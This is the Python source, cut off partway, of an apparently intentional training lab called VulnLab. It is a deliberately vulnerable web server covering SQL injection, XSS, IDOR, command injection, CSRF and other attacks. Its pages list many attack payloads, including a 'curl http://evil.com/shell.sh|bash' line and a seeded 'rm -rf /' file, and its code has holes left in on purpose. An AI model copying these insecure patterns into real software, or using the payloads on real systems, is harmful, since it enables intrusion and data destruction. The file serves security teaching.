#!/usr/bin/env python3
"""
VULNLAB - 30 Attacks | 370+ Input Types | Real Working Handlers
WARNING: INTENTIONALLY VULNERABLE. Use ONLY for learning!
"""

from http.server import HTTPServer, BaseHTTPRequestHandler
from urllib.parse import urlparse, parse_qs, unquote, quote
import json, os, subprocess, sqlite3, hashlib, time, base64, re, random, string, hmac, struct

DB_PATH = "/home/kira/pentest-lab/vulnlab.db"
UPLOAD_DIR = "/home/kira/pentest-lab/uploads"
SECRET_DIR = "/home/kira/pentest-lab/secret"

def setup_db():
    conn = sqlite3.connect(DB_PATH)
    c = conn.cursor()
    for t in ["users","products","notes","orders","comments","api_keys","sessions"]:
        c.execute(f"DROP TABLE IF EXISTS {t}")
    c.execute("""CREATE TABLE users (
        id INTEGER PRIMARY KEY, username TEXT, password TEXT, role TEXT, secret TEXT, email TEXT
    )""")
    c.execute("""CREATE TABLE products (
        id INTEGER PRIMARY KEY, name TEXT, price INTEGER, description TEXT, category TEXT
    )""")
    c.execute("""CREATE TABLE notes (
        id INTEGER PRIMARY KEY, user_id INTEGER, title TEXT, content TEXT
    )""")
    c.execute("""CREATE TABLE orders (
        id INTEGER PRIMARY KEY, user_id INTEGER, product TEXT, price INTEGER, coupon TEXT
    )""")
    c.execute("""CREATE TABLE comments (
        id INTEGER PRIMARY KEY, user_id INTEGER, comment TEXT, created TEXT
    )""")
    c.execute("""CREATE TABLE api_keys (
        id INTEGER PRIMARY KEY, user_id INTEGER, key TEXT, permissions TEXT
    )""")
    c.execute("""CREATE TABLE sessions (
        id INTEGER PRIMARY KEY, token TEXT, user_id INTEGER, role TEXT
    )""")
    users = [
        (1,"admin","admin123","admin","FLAG{you_found_admin}","admin@vulnlab.com"),
        (2,"guest","guest","user","FLAG{hello_guest}","guest@vulnlab.com"),
        (3,"test","test123","user","FLAG{test_account}","test@vulnlab.com"),
        (4,"james","password1","user","FLAG{james_secret}","james@vulnlab.com"),
        (5,"sara","sara2024","moderator","FLAG{sara_moderator}","sara@vulnlab.com"),
    ]
    c.executemany("INSERT INTO users VALUES (?,?,?,?,?,?)", users)
    products = [
        (1,"Laptop",999,"Fast laptop","electronics"),
        (2,"Phone",699,"Smart phone","electronics"),
        (3,"Tablet",499,"Nice tablet","electronics"),
        (4,"Headphones",199,"Wireless headphones","accessories"),
        (5,"Keyboard",89,"Mechanical keyboard","accessories"),
    ]
    c.executemany("INSERT INTO products VALUES (?,?,?,?,?)", products)
    api_keys = [
        (1,1,"sk-admin-abc123","read,write,delete"),
        (2,2,"sk-guest-def456","read"),
    ]
    c.executemany("INSERT INTO api_keys VALUES (?,?,?,?)", api_keys)
    sessions = [
        (1,"sess-admin-abc123",1,"admin"),
        (2,"sess-guest-def456",2,"user"),
    ]
    c.executemany("INSERT INTO sessions VALUES (?,?,?,?)", sessions)
    conn.commit()
    conn.close()

setup_db()
os.makedirs(UPLOAD_DIR, exist_ok=True)
os.makedirs(SECRET_DIR, exist_ok=True)
for fname, content in [
    ("flag.txt","FLAG{lfi_master_you_read_server_files}"),
    ("passwords.txt","admin:admin123\njames:password1\nsara:sara2024"),
    ("config.txt","DB_PASSWORD=supersecret123\nAPI_KEY=sk-1234567890abcdef"),
    ("backup.py.bak","import os\nos.system('rm -rf /')"),
]:
    with open(os.path.join(SECRET_DIR, fname), "w") as f:
        f.write(content)

COUPONS = {"SAVE10":10,"SAVE20":20,"HALFOFF":50}
COUPON_USES = {}
CART = {"total":0,"items":[],"coupon":None}
LOGIN_ATTEMPTS = {}
CACHE_STORE = {}

JWT_SECRET = "vulnl4b_secret_k3y_2024"

CSS = """<style>
body{font-family:Consolas,monospace;background:#1a1a2e;color:#e0e0e0;padding:20px;margin:0}
h1{color:#00d4ff}h2{color:#ff6b6b}h3{color:#4ecdc4}
a{color:#00d4ff}input,button,textarea,select{font-family:Consolas,monospace;padding:8px;margin:5px;
background:#0d1117;color:#c9d1d9;border:1px solid #30363d;border-radius:4px}
button{background:#00d4ff;color:#0d1117;cursor:pointer;font-weight:bold}
.nav{margin:20px 0}.nav a{margin-right:8px;margin-bottom:8px;padding:8px 12px;background:#16213e;
border-radius:4px;text-decoration:none;display:inline-block;font-size:11pt}
.card{background:#16213e;padding:15px;margin:10px 0;border-radius:6px;border-left:3px solid #4ecdc4}
pre{background:#0d1117;padding:15px;border-radius:6px;border:1px solid #30363d;overflow-x:auto}
.level{background:#0d1117;padding:10px;margin:5px 0;border-radius:4px;border:1px solid #30363d;font-size:10pt}
</style>"""

def query_db(sql, one=False):
    sql = sql.replace('/**/', ' ').replace('&&', ' AND ').replace('||', ' OR ')
    # Handle # and -- comments
    if '#' in sql:
        sql = sql[:sql.index('#')]
    # Handle -- comment (with or without space after)
    dd_idx = sql.find('--')
    while dd_idx >= 0:
        sql = sql[:dd_idx]
        break
    statements = [s.strip() for s in sql.split(';') if s.strip()]
    if len(statements) > 1:
        all_rows = []
        last_error = None
        for stmt in statements:
            conn = sqlite3.connect(DB_PATH)
            conn.row_factory = sqlite3.Row
            c = conn.cursor()
            try:
                c.execute(stmt)
                if stmt.upper().lstrip().startswith('SELECT'):
                    all_rows.extend(c.fetchall())
            except Exception as e:
                last_error = str(e)
            conn.commit()
            conn.close()
        if all_rows:
            return all_rows
        elif last_error:
            return last_error
        else:
            return []
    conn = sqlite3.connect(DB_PATH)
    conn.row_factory = sqlite3.Row
    c = conn.cursor()
    try:
        c.execute(sql)
        rows = c.fetchall() if not one else c.fetchone()
    except Exception as e:
        rows = str(e)
    conn.commit()
    conn.close()
    return rows
    conn = sqlite3.connect(DB_PATH)
    conn.row_factory = sqlite3.Row
    c = conn.cursor()
    try:
        c.execute(sql)
        rows = c.fetchall() if not one else c.fetchone()
    except Exception as e:
        rows = str(e)
    conn.commit()
    conn.close()
    return rows

def simple_jwt_encode(payload, secret=JWT_SECRET):
    def b64(data):
        return base64.urlsafe_b64encode(json.dumps(data).encode()).decode().rstrip('=')
    header = {"alg":"HS256","typ":"JWT"}
    h = b64(header)
    p = b64(payload)
    sig = hmac.new(secret.encode(), f"{h}.{p}".encode(), hashlib.sha256).hexdigest()[:32]
    return f"{h}.{p}.{sig}"

def simple_jwt_decode(token, secret=JWT_SECRET):
    def b64d(s):
        s += '=' * (4 - len(s) % 4)
        return json.loads(base64.urlsafe_b64decode(s))
    parts = token.split('.')
    if len(parts) != 3:
        return None
    try:
        return b64d(parts[1])
    except:
        return None

def write_file(path, content):
    with open(path, "w") as f:
        f.write(content)

class Handler(BaseHTTPRequestHandler):
    def log_message(self, fmt, *args):
        print(f"[REQ] {fmt % args}")

    def resp(self, code, html):
        self.send_response(code)
        self.send_header("Content-Type", "text/html; charset=utf-8")
        self.end_headers()
        self.wfile.write(html.encode() if isinstance(html, str) else html)

    def json_resp(self, code, data):
        self.send_response(code)
        self.send_header("Content-Type", "application/json")
        self.end_headers()
        self.wfile.write(json.dumps(data, indent=2).encode())

    # =====================================================================
    # HOME PAGE
    # =====================================================================
    def do_GET(self):
        p = urlparse(self.path)
        path, q = p.path, parse_qs(p.query)

        if path == "/":
            self.resp(200, f"""<!DOCTYPE html><html><head>{CSS}</head><body>
<h1>VulnLab - 30 Attacks - 370+ Input Types</h1>
<div class="nav">
<a href="/login">1.SQLi(34)</a><a href="/search">2.XSS(26)</a>
<a href="/admin">3.IDOR(14)</a><a href="/api/users">4.Leak(12)</a>
<a href="/headers">5.Headers(12)</a><a href="/command">6.CmdInj(16)</a>
<a href="/upload">7.Upload(11)</a><a href="/csrf">8.CSRF(8)</a>
<a href="/redirect">9.Redirect(8)</a><a href="/lfi">10.LFI(16)</a>
<a href="/ssrf">11.SSRF(12)</a><a href="/cookie">12.Cookie(10)</a>
<a href="/jwt">13.JWT(10)</a><a href="/xxe">14.XXE(6)</a>
<a href="/ssti">15.SSTI(10)</a><a href="/race">16.Race(6)</a>
<a href="/shop">17.BizLogic(8)</a><a href="/smuggle">18.Smuggle(5)</a>
<a href="/graphql">19.GraphQL(8)</a><a href="/bola">20.BOLA(6)</a>
<a href="/crlf">21.CRLF(6)</a><a href="/host-inject">22.Host(5)</a>
<a href="/verb">23.Verb(6)</a><a href="/clickjack">24.Clickjack(4)</a>
<a href="/jsonp">25.JSONP(5)</a><a href="/cache">26.Cache(5)</a>
<a href="/ws">27.WebSocket(4)</a><a href="/proto">28.Proto(5)</a>
<a href="/deser">29.Deser(5)</a><a href="/redos">30.ReDoS(4)</a>
</div>
<h2>370+ Input Types - ALL real working handlers</h2>
</body></html>""")
            return

        # =================================================================
        # 1. SQL INJECTION
        # =================================================================
        if path == "/login":
            self.resp(200, f"""<!DOCTYPE html><html><head>{CSS}</head><body>
<h1>1. SQL Injection (34 Types)</h1><div class="nav"><a href="/">Back</a></div>
<form method="POST" action="/login">
<div><label>Username:</label><br><input type="text" name="username" style="width:300px"></div>
<div><label>Password:</label><br><input type="password" name="password" style="width:300px"></div>
<div><button type="submit">Login</button></div></form>
<div class="card"><h3>All 34 Input Types:</h3>
<div class="level"><b>A:</b> admin' --</div>
<div class="level"><b>B:</b> ' OR 1=1 --</div>
<div class="level"><b>C:</b> admin' OR '1'='1</div>
<div class="level"><b>D:</b> ' UNION SELECT 1,2,3,4,5,6--</div>
<div class="level"><b>E:</b> admin'; SELECT * FROM users--</div>
<div class="level"><b>F:</b> '/**/OR/**/1=1--</div>
<div class="level"><b>G:</b> admin' AND 1=1-- vs admin' AND 1=2--</div>
<div class="level"><b>H:</b> %2527%2520OR%25201%253D1--</div>
<div class="level"><b>I:</b> admin' oR '1'='1</div>
<div class="level"><b>J:</b> admin' && 1=1--</div>
<div class="level"><b>K:</b> admin' AND (SELECT 'a' FROM users LIMIT 1)='a'--</div>
<div class="level"><b>L:</b> ' UNION ALL SELECT NULL,NULL,NULL,NULL,NULL,NULL--</div>
<div class="level"><b>M:</b> admin' ORDER BY 1--</div>
<div class="level"><b>N:</b> admin' GROUP BY id HAVING 1=1--</div>
<div class="level"><b>O:</b> INSERT: /register → admin','hacked','admin','x','y')--</div>
<div class="level"><b>P:</b> UPDATE: /changepw → x' OR 1=1-- (updates ALL users!)</div>
<div class="level"><b>Q:</b> Error: admin' AND 1=CAST((SELECT password FROM users LIMIT 1) AS INT)-- (note: space after --)</div>
<div class="level"><b>R:</b> Second-order: Use O to register admin user, then login with those creds</div>
<div class="level"><b>S:</b> Time blind: admin' AND (SELECT randomblob(500000000))--</div>
<div class="level"><b>T:</b> Bool extract: admin' AND SUBSTRING(password,1,1)='a'--</div>
<div class="level"><b>U:</b> Comment var: admin'/**/OR/**/1=1-- (SQL comment)</div>
<div class="level"><b>V:</b> OR bypass: admin'/**/OR/**/'1'='1</div>
<div class="level"><b>W:</b> IN clause: admin' AND 1 IN (SELECT 1)--</div>
<div class="level"><b>X:</b> EXISTS: admin' AND (SELECT 1 FROM users WHERE 1=1)--</div>
<div class="level"><b>Y:</b> BETWEEN: admin' AND 1 BETWEEN 0 AND 2--</div>
<div class="level"><b>Z:</b> NOT: admin' AND NOT 1=2--</div>
<div class="level"><b>AA:</b> CHAR: admin' AND CHAR(65)=CHAR(65)--</div>
<div class="level"><b>BB:</b> LIKE: admin' AND username LIKE 'a%'--</div>
<div class="level"><b>CC:</b> Multi stacked: admin';SELECT 1;SELECT 2--</div>
<div class="level"><b>DD:</b> Multi-line: admin'%0aOR%0a1=1--</div>
<div class="level"><b>EE:</b> Width bypass: admin'/**/ /**/OR/**/ /**/1=1--</div>
<div class="level"><b>FF:</b> Function: admin' AND LENGTH('a')=1--</div>
<div class="level"><b>GG:</b> WHERE rewrite: 1' AND 1=1 OR username='admin'--</div>
</div></body></html>""")
            return

        # =================================================================
        # SQLi Registration & Password Change (for INSERT/UPDATE inject)
        # =================================================================
        if path == "/register":
            self.resp(200, f"""<!DOCTYPE html><html><head>{CSS}</head><body>
<h1>Registration (for SQLi INSERT inject)</h1><div class="nav"><a href="/login">Back to SQLi</a></div>
<form method="POST" action="/register">
<div><label>Username:</label><br><input type="text" name="username" style="width:300px"></div>
<div><label>Password:</label><br><input type="password" name="password" style="width:300px"></div>
<div><button type="submit">Register</button></div></form>
<div class="card"><h3>SQLi Types:</h3>
<div class="level"><b>O - INSERT inject:</b> admin','hacked','admin','x','y')--</div>
<div class="level"><b>P - UPDATE inject:</b> Use /changepw → x' OR 1=1--</div>
<div class="level"><b>R - Second-order:</b> Register with O (INSERT inject) to create admin, then login with those creds</div></div></body></html>""")
            return

        if path == "/changepw":
            self.resp(200, f"""<!DOCTYPE html><html><head>{CSS}</head><body>
<h1>Change Password (for SQLi UPDATE inject)</h1><div class="nav"><a href="/login">Back to SQLi</a></div>
<form method="POST" action="/changepw">
<div><label>Username:</label><br><input type="text" name="username" style="width:300px"></div>
<div><label>Current Password:</label><br><input type="password" name="password" style="width:300px"></div>
<div><label>New Password:</label><br><input type="text" name="new_password" style="width:300px"></div>
<div><button type="submit">Change</button></div></form>
<div class="card"><h3>SQLi Type:</h3>
<div class="level"><b>P - UPDATE inject:</b> x' OR 1=1-- (updates ALL users!)</div></div></body></html>""")
            return

        # =================================================================
        # 2. XSS
        # =================================================================
        if path == "/search":
            qval = q.get("q", [""])[0]
            results_html = ""
            if qval:
                results_html = f"<div class='card'><h3>Search results for: {qval}</h3><p>You searched for: '{qval}' - found 1 result</p></div>"
            else:
                results_html = "<p>Type something to search</p>"
            anti_loop = '<script>let _x=0;const _o=alert;window.alert=function(m){if(++_x<=5){_o(m)}else{document.title="XSS stopped ("+_x+" alerts)"}};</script>'
            self.resp(200, f"""<!DOCTYPE html><html><head>{CSS}{anti_loop}</head><body>
<h1>2. XSS (26 Types)</h1><div class="nav"><a href="/">Back</a></div>
<form><input type="text" name="q" value="{qval}" style="width:300px">
<button type="submit">Search</button></form>
<div style="margin-top:15px">{results_html}</div>
<div class="card"><h3>All 26 Input Types:</h3>
<div class="level"><b>A:</b> &lt;script&gt;alert('XSS')&lt;/script&gt;</div>
<div class="level"><b>B:</b> &lt;img src=x onerror=alert(1)&gt;</div>
<div class="level"><b>C:</b> &lt;svg onload=alert(1)&gt;</div>
<div class="level"><b>D:</b> " onmouseover="alert(1)</div>
<div class="level"><b>E:</b> &lt;scr&lt;script&gt;ipt&gt;alert(1)&lt;/scr&lt;/script&gt;ipt&gt;</div>
<div class="level"><b>F:</b> &lt;style&gt;body{{background:red}}&lt;/style&gt;</div>
<div class="level"><b>G:</b> ${{7*7}}</div>
<div class="level"><b>H:</b> " onfocus=alert(1) autofocus="</div>
<div class="level"><b>I:</b> ';alert(1)//</div>
<div class="level"><b>J:</b> jaVasCript:/*-/*`/*\\`/*'/*"/**/(/* */oNcLiCk=alert())//</div>
<div class="level"><b>K:</b> &lt;noscript&gt;&lt;p title="&lt;/noscript&gt;&lt;img onerror=alert(1)&gt;"&gt;</div>
<div class="level"><b>L:</b> javascript:alert(1) in href</div>
<div class="level"><b>M:</b> data:text/html,&lt;script&gt;alert(1)&lt;/script&gt;</div>
<div class="level"><b>N:</b> &amp;lt;script&amp;gt;alert(1)&amp;lt;/script&amp;gt;</div>
<div class="level"><b>O:</b> &lt;scri&#09;pt&gt;alert(1)&lt;/scri&#09;pt&gt;</div>
<div class="level"><b>P:</b> &lt;svg/onload=alert(1)&gt;</div>
<div class="level"><b>Q:</b> &lt;math&gt;&lt;mtext&gt;&lt;table&gt;&lt;mglyph&gt;&lt;svg&gt;&lt;mtext&gt;&lt;textarea&gt;&lt;path id="&lt;/textarea&gt;&lt;img onerror=alert(1)&gt;</div>
<div class="level"><b>R:</b> &lt;a href="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg=="&gt;click&lt;/a&gt;</div>
<div class="level"><b>S:</b> Hex: &lt;script&gt;\\x61\\x6c\\x65\\x72\\x74(1)&lt;/script&gt;</div>
<div class="level"><b>T:</b> Unicode: &lt;script&gt;\\u0061lert(1)&lt;/script&gt;</div>
<div class="level"><b>U:</b> Null byte: &lt;scri%00pt&gt;alert(1)&lt;/scri%00pt&gt;</div>
<div class="level"><b>V:</b> &lt;div onmouseover=alert(1)&gt;hover me&lt;/div&gt;</div>
<div class="level"><b>W:</b> &lt;body onload=alert(1)&gt;</div>
<div class="level"><b>X:</b> &lt;iframe src="javascript:alert(1)"&gt;</div>
<div class="level"><b>Y:</b> &lt;details open ontoggle=alert(1)&gt;</div>
<div class="level"><b>Z:</b> &lt;input onfocus=alert(1) autofocus&gt;</div>
</div></body></html>""")
            return

        # =================================================================
        # 3. IDOR
        # =================================================================
        if path == "/admin":
            uid = q.get("user_id", ["1"])[0]
            rows = query_db(f"SELECT * FROM users WHERE id = {uid}")
            if rows and not isinstance(rows, str):
                r = rows[0]
                result = f"ID:{r['id']} User:{r['username']} Role:{r['role']} Secret:{r['secret']} Email:{r['email']}"
            else:
                result = str(rows) if isinstance(rows, str) else "User not found"
            self.resp(200, f"""<!DOCTYPE html><html><head>{CSS}</head><body>
<h1>3. IDOR (14 Types)</h1><div class="nav"><a href="/">Back</a></div>
<div class="card"><h3>Result for user_id={uid}</h3><pre>{result}</pre></div>
<div class="card"><h3>All 14 Input Types:</h3>
<div class="level"><b>A:</b> /admin?user_id=2 (sequential)</div>
<div class="level"><b>B:</b> /admin?user_id=0 (zero)</div>
<div class="level"><b>C:</b> /admin?user_id=-1 (negative)</div>
<div class="level"><b>D:</b> /admin?user_id=9999 (large)</div>
<div class="level"><b>E:</b> /admin?user_id=admin (string)</div>
<div class="level"><b>F:</b> /admin?user_id=1 OR 1=1 (SQL in ID)</div>
<div class="level"><b>G:</b> /admin?user_id=../../etc/passwd (path traversal)</div>
<div class="level"><b>H:</b> /admin?user_id=0x31 (hex)</div>
<div class="level"><b>I:</b> /admin?user_id=Mg== (base64 of 2)</div>
<div class="level"><b>J:</b> /admin?user_id=1.0 (float)</div>
<div class="level"><b>K:</b> /admin?user_id=true (boolean)</div>
<div class="level"><b>L:</b> /admin?user_id=2%00 (null byte)</div>
<div class="level"><b>M:</b> /admin?uid=2 (param name change)</div>
<div class="level"><b>N:</b> /admin?user_id[]=2 (array)</div>
</div></body></html>""")
            return

        # =================================================================
        # 4. INFO LEAK
        # =================================================================
        if path == "/api/users":
            self.resp(200, f"""<!DOCTYPE html><html><head>{CSS}</head><body>
<h1>4. Info Leak (12 Types)</h1><div class="nav"><a href="/">Back</a></div>
<p><a href="/api/users/json">Users JSON</a> | <a href="/api/products/json">Products JSON</a></p>
<div class="card"><h3>All 12 Input Types:</h3>
<div class="level"><b>A:</b> Visit /api/users/json</div>
<div class="level"><b>B:</b> curl /api/users/json</div>
<div class="level"><b>C:</b> curl | python3 -m json.tool</div>
<div class="level"><b>D:</b> curl | grep password</div>
<div class="level"><b>E:</b> curl /robots.txt (hidden paths)</div>
<div class="level"><b>F:</b> curl /vuln_app.py (source code)</div>
<div class="level"><b>G:</b> curl /uploads/ (directory listing)</div>
<div class="level"><b>H:</b> curl -I / (response headers)</div>
<div class="level"><b>I:</b> curl /doesnotexist (error leak)</div>
<div class="level"><b>J:</b> curl /secret/config.txt (config)</div>
<div class="level"><b>K:</b> curl /vuln_app.py.bak (backup)</div>
<div class="level"><b>L:</b> curl /secret/flag.txt (flag)</div>
</div></body></html>""")
            return

        if path == "/api/users/json":
            rows = query_db("SELECT * FROM users")
            self.json_resp(200, [dict(r) for r in rows])
            return

        if path == "/api/products/json":
            rows = query_db("SELECT * FROM products")
            self.json_resp(200, [dict(r) for r in rows])
            return

        if path == "/robots.txt":
            self.send_response(200)
            self.send_header("Content-Type", "text/plain")
            self.end_headers()
            self.wfile.write(b"User-agent: *\nDisallow: /secret/\nDisallow: /admin\nDisallow: /api/\n")
            return

        if path.startswith("/uploads/"):
            try:
                with open(os.path.join(UPLOAD_DIR, path[9:]), "rb") as f:
                    data = f.read()
                self.send_response(200)
                self.end_headers()
                self.wfile.write(data)
            except:
                self.resp(404, "Not found")
            return

        if path == "/secret/flag.txt" or path == "/secret/config.txt" or path == "/secret/passwords.txt":
            try:
                with open(os.path.join(SECRET_DIR, path[8:]), "r") as f:
                    content = f.read()
                self.send_response(200)
                self.send_header("Content-Type", "text/plain")
                self.end_headers()
                self.wfile.write(content.encode())
            except:
                self.resp(404, "Not found")
            return

        # Serve vuln_app.py as source
        if path == "/vuln_app.py":
            try:
                with open("/home/kira/pentest-lab/vuln_app.py", "r") as f:
                    content = f.read()
                self.send_response(200)
                self.send_header("Content-Type", "text/plain")
                self.end_headers()
                self.wfile.write(content[:5000].encode())
            except:
                self.resp(404, "Not found")
            return

        if path == "/.env":
            self.send_response(200)
            self.send_header("Content-Type", "text/plain")
            self.end_headers()
            self.wfile.write(b"SECRET_KEY=super_secret_123\nDB_PASS=supersecret123\nAPI_KEY=sk-1234567890")
            return

        # =================================================================
        # 5. HEADERS
        # =================================================================
        if path == "/headers":
            role = "guest"
            if self.headers.get("X-Forwarded-For","") == "127.0.0.1":
                role = "admin (XFF bypass)"
            if self.headers.get("X-Admin","") == "true":
                role = "admin (X-Admin bypass)"
            if self.headers.get("X-Real-IP","") == "10.0.0.1":
                role = "admin (Real-IP bypass)"
            if self.headers.get("Referer","") == "http://admin.local":
                role = "admin (Referer bypass)"
            if "role=admin" in self.headers.get("Cookie",""):
                role = "admin (Cookie bypass)"
            if self.headers.get("Authorization","") == "Bearer admin":
                role = "admin (Auth bypass)"
            ua = self.headers.get("User-Agent","")
            blocked = "sqlmap" in ua.lower() or "nikto" in ua.lower()
            self.resp(200, f"""<!DOCTYPE html><html><head>{CSS}</head><body>
<h1>5. Headers (12 Types)</h1><div class="nav"><a href="/">Back</a></div>
<div class="card"><h3>Your Role: {role}</h3><pre>{'BLOCKED - scanner detected!' if blocked else 'Access granted'}</pre></div>
<div class="card"><h3>Your Headers:</h3><pre>{str(self.headers)}</pre></div>
<div class="card"><h3>All 12 Input Types:</h3>
<div class="level"><b>A:</b> curl -H "X-Forwarded-For: 127.0.0.1" /headers</div>
<div class="level"><b>B:</b> curl -H "Referer: http://admin.local" /headers</div>
<div class="level"><b>C:</b> curl -H "Host: admin.local" /headers</div>
<div class="level"><b>D:</b> curl -H "X-Admin: true" /headers</div>
<div class="level"><b>E:</b> curl -H "Content-Type: application/json" /headers</div>
<div class="level"><b>F:</b> curl -H "User-Agent: sqlmap/1.0" /headers</div>
<div class="level"><b>G:</b> curl -H "Cookie: role=admin" /headers</div>
<div class="level"><b>H:</b> curl -H "X-Real-IP: 10.0.0.1" /headers</div>
<div class="level"><b>I:</b> curl -H "Authorization: Bearer admin" /headers</div>
<div class="level"><b>J:</b> curl -H "If-None-Match: abc" /headers</div>
<div class="level"><b>K:</b> curl -H "X-Forwarded-Host: evil.com" /headers</div>
<div class="level"><b>L:</b> curl -H "Accept-Language: en-US" /headers</div>
</div></body></html>""")
            return

        # =================================================================
        # 6. COMMAND INJECTION
        # =================================================================
        if path == "/command":
            self.resp(200, f"""<!DOCTYPE html><html><head>{CSS}</head><body>
<h1>6. Command Injection (16 Types)</h1><div class="nav"><a href="/">Back</a></div>
<form method="POST" action="/command">
<div><label>Ping server:</label><br>
<input type="text" name="host" placeholder="localhost" style="width:300px">
<button type="submit">Ping</button></div></form>
<div class="card"><h3>All 16 Input Types:</h3>
<div class="level"><b>A:</b> localhost; whoami</div>
<div class="level"><b>B:</b> localhost | id</div>
<div class="level"><b>C:</b> localhost && cat /etc/passwd</div>
<div class="level"><b>D:</b> localhost `whoami`</div>
<div class="level"><b>E:</b> localhost $(whoami)</div>
<div class="level"><b>F:</b> localhost%0Awhoami</div>
<div class="level"><b>G:</b> localhost$IFS whoami</div>
<div class="level"><b>H:</b> cat /etc/p*</div>
<div class="level"><b>I:</b> python3 -c "import os;os.system('id')"</div>
<div class="level"><b>J:</b> echo "shell" > /tmp/hack.txt</div>
<div class="level"><b>K:</b> localhost{{cat,/etc/passwd}}</div>
<div class="level"><b>L:</b> $HOME</div>
<div class="level"><b>M:</b> cat&lt;&lt;&lt;$(whoami)</div>
<div class="level"><b>N:</b> (whoami)</div>
<div class="level"><b>O:</b> localhost$'\x20'whoami</div>
<div class="level"><b>P:</b> curl http://evil.com/shell.sh|bash</div>
</div></body></html>""")
            return

        # =================================================================
        # 7. FILE UPLOAD
        # =================================================================
        if path == "/upload":
            files = os.listdir(UPLOAD_DIR) if os.path.exists(UPLOAD_DIR) else []
            files_html = ''.join(f'<div class="card"><a href="/uploads/{f}">{f}</a></div>' for f in files) if files else '<p>None yet</p>'
            self.resp(200, f"""<!DOCTYPE html><html><head>{CSS}</head><body>
<h1>7. File Upload (11 Types)</h1><div class="nav"><a href="/">Back</a></div>
<form method="POST" action="/upload" enctype="multipart/form-data">
<div><input type="file" name="file"><button type="submit">Upload</button></div></form>
<h3>Uploaded Files:</h3>{files_html}
<div class="card"><h3>All 11 Input Types:</h3>
<div class="level"><b>A:</b> Normal file: test.txt</div>
<div class="level"><b>B:</b> Double extension: shell.php.jpg</div>
<div class="level"><b>C:</b> Null byte: shell.php%00.jpg</div>
<div class="level"><b>D:</b> Content-Type: .php with image/png</div>
<div class="level"><b>E:</b> Polyglot: both image and code</div>
<div class="level"><b>F:</b> Path traversal: ../../../etc/cron.d/hack</div>
<div class="level"><b>G:</b> SVG XSS: .svg with &lt;script&gt;</div>
<div class="level"><b>H:</b> MIME bypass: .php with GIF89a</div>
<div class="level"><b>I:</b> .htaccess upload to change parsing</div>
<div class="level"><b>J:</b> Image metadata: EXIF with PHP</div>
<div class="level"><b>K:</b> Large file: memory exhaustion</div>
</div></body></html>""")
            return

        # =================================================================
        # 8. CSRF
        # =================================================================
        if path == "/csrf":
            self.resp(200, f"""<!DOCTYPE html><html><head>{CSS}</head><body>
<h1>8. CSRF (8 Types)</h1><div class="nav"><a href="/">Back</a></div>
<form method="POST" action="/csrf_change">
<div><label>New Password:</label><br>
<input type="password" name="new_password" style="width:300px">
<button type="submit">Change Password</button></div></form>
<div class="card"><h3>Attack Pages (open in new tab):</h3>
<a href="/csrf_attack_form">A - Auto-submit form</a><br>
<a href="/csrf_attack_img">B - Image tag</a><br>
<a href="/csrf_attack_ajax">C - AJAX fetch</a><br>
<a href="/csrf_attack_json">D - JSON text/plain</a><br>
<a href="/csrf_attack_iframe">E - Hidden iframe</a><br>
<a href="/csrf_attack_beacon">F - sendBeacon</a><br>
<a href="/csrf_change?new_password=CSRF_HACKED">G - GET-based (visit this link)</a><br>
</div>
<div class="card"><h3>All 8 Input Types:</h3>
<div class="level"><b>A:</b> Auto-submit form POST</div>
<div class="level"><b>B:</b> &lt;img src="/csrf_change?pw=hack"&gt;</div>
<div class="level"><b>C:</b> fetch() POST request</div>
<div class="level"><b>D:</b> Content-Type: text/plain</div>
<div class="level"><b>E:</b> &lt;iframe&gt; with POST</div>
<div class="level"><b>F:</b> navigator.sendBeacon()</div>
<div class="level"><b>G:</b> GET /csrf_change?new_password=hack</div>
<div class="level"><b>H:</b> XSS+CSRF combined</div>
</div></body></html>""")
            return

        if path == "/csrf_attack_form":
            self.resp(200, """<!DOCTYPE html><html><head><style>body{background:#1a1a2e;color:#e0e0e0;font-family:monospace;padding:20px}</style></head><body>
<h2>CSRF Attack - Auto Submit</h2><p>This page auto-submits a form to change your password!</p>
<form id="f" method="POST" action="http://localhost:8888/csrf_change">
<input type="hidden" name="new_password" value="HACKED_BY_CSRF">
</form>
<script>document.getElementById('f').submit();</script>
<p>If password changed to HACKED_BY_CSRF, attack worked!</p>
<a href="/">Back</a></body></html>""")
            return

        if path == "/csrf_attack_img":
            self.resp(200, """<!DOCTYPE html><html><head><style>body{background:#1a1a2e;color:#e0e0e0;font-family:monospace;padding:20px}</style></head><body>
<h2>CSRF Attack - Image Tag</h2><p>Image tag triggers GET request:</p>
<img src="http://localhost:8888/csrf_change?new_password=IMG_HACKED" style="display:none">
<p>Password should be changed to IMG_HACKED</p>
<a href="/">Back</a></body></html>""")
            return

        if path == "/csrf_attack_ajax":
            self.resp(200, """<!DOCTYPE html><html><head><style>body{background:#1a1a2e;color:#e0e0e0;font-family:monospace;padding:20px}</style></head><body>
<h2>CSRF Attack - AJAX</h2><p>Fetch POST request:</p>
<div id="r">Sending...</div>
<script>
fetch('http://localhost:8888/csrf_change',{method:'POST',headers:{'Content-Type':'application/x-www-form-urlencoded'},body:'new_password=AJAX_HACKED'}).then(r=>r.text()).then(t=>document.getElementById('r').innerHTML='Done! Password changed to AJAX_HACKED').catch(e=>document.getElementById('r').innerHTML='Error: '+e);
</script>
<a href="/">Back</a></body></html>""")
            return

        if path == "/csrf_attack_json":
            self.resp(200, """<!DOCTYPE html><html><head><style>body{background:#1a1a2e;color:#e0e0e0;font-family:monospace;padding:20px}</style></head><body>
<h2>CSRF Attack - JSON text/plain</h2>
<div id="r">Sending...</div>
<script>
fetch('http://localhost:8888/csrf_change',{method:'POST',headers:{'Content-Type':'text/plain'},body:'new_password=JSON_HACKED'}).then(()=>document.getElementById('r').innerHTML='Done!').catch(e=>document.getElementById('r').innerHTML='Error: '+e);
</script>
<a href="/">Back</a></body></html>""")
            return

        if path == "/csrf_attack_iframe":
            self.resp(200, """<!DOCTYPE html><html><head><style>body{background:#1a1a2e;color:#e0e0e0;font-family:monospace;padding:20px}</style></head><body>
<h2>CSRF Attack - Hidden iframe</h2>
<iframe name="f" style="display:none"></iframe>
<form method="POST" action="http://localhost:8888/csrf_change" target="f">
<input type="hidden" name="new_password" value="IFRAME_HACKED">
</form>
<script>document.forms[0].submit();</script>
<p>Password changed to IFRAME_HACKED</p>
<a href="/">Back</a></body></html>""")
            return

        if path == "/csrf_attack_beacon":
            self.resp(200, """<!DOCTYPE html><html><head><style>body{background:#1a1a2e;color:#e0e0e0;font-family:monospace;padding:20px}</style></head><body>
<h2>CSRF Attack - sendBeacon</h2>
<div id="r">Sending...</div>
<script>
